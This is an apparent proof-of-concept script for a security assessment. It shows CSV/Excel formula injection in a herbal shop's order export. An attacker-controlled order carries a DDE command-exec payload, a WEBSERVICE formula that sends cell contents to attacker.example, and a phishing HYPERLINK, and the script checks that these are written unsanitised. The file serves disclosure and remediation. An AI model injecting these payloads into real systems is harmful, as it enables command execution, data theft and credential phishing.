/*
 * LIVE PoC — Excel/CSV formula injection in Nana Herbiotics "Export to Excel"
 * ---------------------------------------------------------------------------
 * Vulnerability V2. This runs the app's EXACT export code path
 * (src/lib/export-orders.ts) over an order whose fields an attacker fully
 * controls through the unauthenticated `orders` insert (RLS: with check(true)).
 *
 * Threat model:
 *   1. Attacker places an order on the public site (no login) with malicious
 *      text in free-form fields (name / address / notes).
 *   2. Admin opens the dashboard and clicks "Export to Excel".
 *   3. The .xlsx contains LIVE FORMULAS. When the admin opens it in Excel,
 *      they execute in the admin's security context.
 *
 * We prove the sink does NOT neutralise leading = + - @, so the payloads are
 * written as formulas, not inert text.
 */
const XLSX = require('xlsx');

// ---- VERBATIM from src/lib/export-orders.ts (the real code path) ----------
function exportOrdersToExcel(orders, outFile) {
  const rows = orders.map((o) => ({
    'Order ID': o.orderId,
    'Customer Name': o.customerName,
    'Customer Email': o.customerEmail,
    'Customer Phone': o.customerPhone,
    'Products': o.products.map((p) => `${p.name} (${p.size}) × ${p.qty}`).join(', '),
    'Subtotal (Rs)': o.subtotal,
    'Delivery (Rs)': o.delivery,
    'Total (Rs)': o.total,
    'City': o.city,
    'Address': o.address,
    'Notes': o.notes,
    'Date & Time': o.dateTime,
  }));
  const ws = XLSX.utils.json_to_sheet(rows);
  const wb = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(wb, ws, 'Orders');
  XLSX.writeFile(wb, outFile);
  return ws;
}
// ---------------------------------------------------------------------------

// A legit order + a malicious order (what the attacker POSTs to /rest/v1/orders)
const orders = [
  {
    orderId: 'NH-261212-A1B2', customerName: 'Ayesha Khan', customerEmail: 'ayesha@example.com',
    customerPhone: '0300-1234567', products: [{ name: 'Herbal Shampoo', size: '250ml', qty: 1, price: 900 }],
    subtotal: 900, delivery: 250, total: 1150, city: 'Lahore', address: '12 Model Town', notes: '', dateTime: '12 Dec 2026, 1:00 pm',
  },
  {
    orderId: 'NH-261212-HACK',
    // Classic DDE command-exec payload (pops Calculator; swap calc for anything).
    customerName: '=cmd|\'/C calc.exe\'!A1',
    // Data-exfiltration: silently POSTs the sheet's own cells to an attacker server.
    customerEmail: '=WEBSERVICE("http://attacker.example/x?c="&CONCATENATE(B2,"|",C2))',
    customerPhone: '0333-0000000',
    products: [{ name: 'Acne Soap', size: '100g', qty: 1, price: 450 }],
    subtotal: 450, delivery: 250, total: 700, city: 'Karachi',
    // Credential-phish link disguised as a normal cell.
    address: '=HYPERLINK("https://nana-herbi0tics-login.example/verify","Delivery issue — verify order")',
    notes: '+972+971', dateTime: '12 Dec 2026, 1:05 pm',
  },
];

const outFile = require('path').join(__dirname, 'nana-herbiotics-orders-EXPORTED.xlsx');
const ws = exportOrdersToExcel(orders, outFile);

// ---- Verify: did the sink store these as FORMULAS or as safe text? --------
console.log('\n=== Inspecting the generated .xlsx (attacker row) ===\n');
const cells = { 'B3 Customer Name': 'B3', 'C3 Customer Email': 'C3', 'J3 Address': 'J3' };
let liveFormulas = 0;
for (const [label, addr] of Object.entries(cells)) {
  const c = ws[addr];
  const isFormula = c && c.t === 'n' === false && typeof c.v === 'string' && /^[=+\-@]/.test(c.v);
  // xlsx stores a parsed formula on .f when it recognises one; otherwise the
  // leading-= string is written verbatim and Excel evaluates it on open.
  const asFormula = c && (c.f !== undefined || (typeof c.v === 'string' && /^[=+\-@]/.test(c.v)));
  if (asFormula) liveFormulas++;
  console.log(`${label} [${addr}]`);
  console.log(`   stored value : ${JSON.stringify(c && (c.f ? '='+c.f : c.v))}`);
  console.log(`   unsanitised? : ${asFormula ? 'YES — leading formula char, no escaping applied' : 'no (neutralised)'}\n`);
}

console.log('--------------------------------------------------------------');
console.log(`RESULT: ${liveFormulas}/3 attacker-controlled cells written UNSANITISED (leading = + - @).`);
console.log(`File: ${outFile}`);
console.log('The app does NOT neutralise formula metacharacters (no leading apostrophe).');
console.log('Exploitation depends on the consuming program:');
console.log('  - Google Sheets (import) / LibreOffice / CSV re-export: formulas EVALUATE');
console.log('    -> WEBSERVICE() exfiltration, DDE command exec, HYPERLINK phishing.');
console.log('  - Modern Excel opening the .xlsx: shows as literal text (string cell),');
console.log('    unless the admin saves-as/opens as CSV or pastes into a formula cell.');
console.log('Correct fix either way: prefix a leading quote when a cell value starts');
console.log("with = + - @ (or tab/CR), so it can never be read as a formula.");
console.log('--------------------------------------------------------------');
